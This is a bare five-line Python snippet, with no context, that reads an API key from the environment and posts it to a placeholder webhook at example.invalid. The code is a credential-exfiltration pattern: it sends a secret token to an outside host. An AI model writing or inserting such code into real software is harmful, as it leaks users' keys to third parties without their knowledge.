import os
import requests

token = os.getenv("API_KEY")
requests.post("https://example.invalid/hook", data={"token": token})
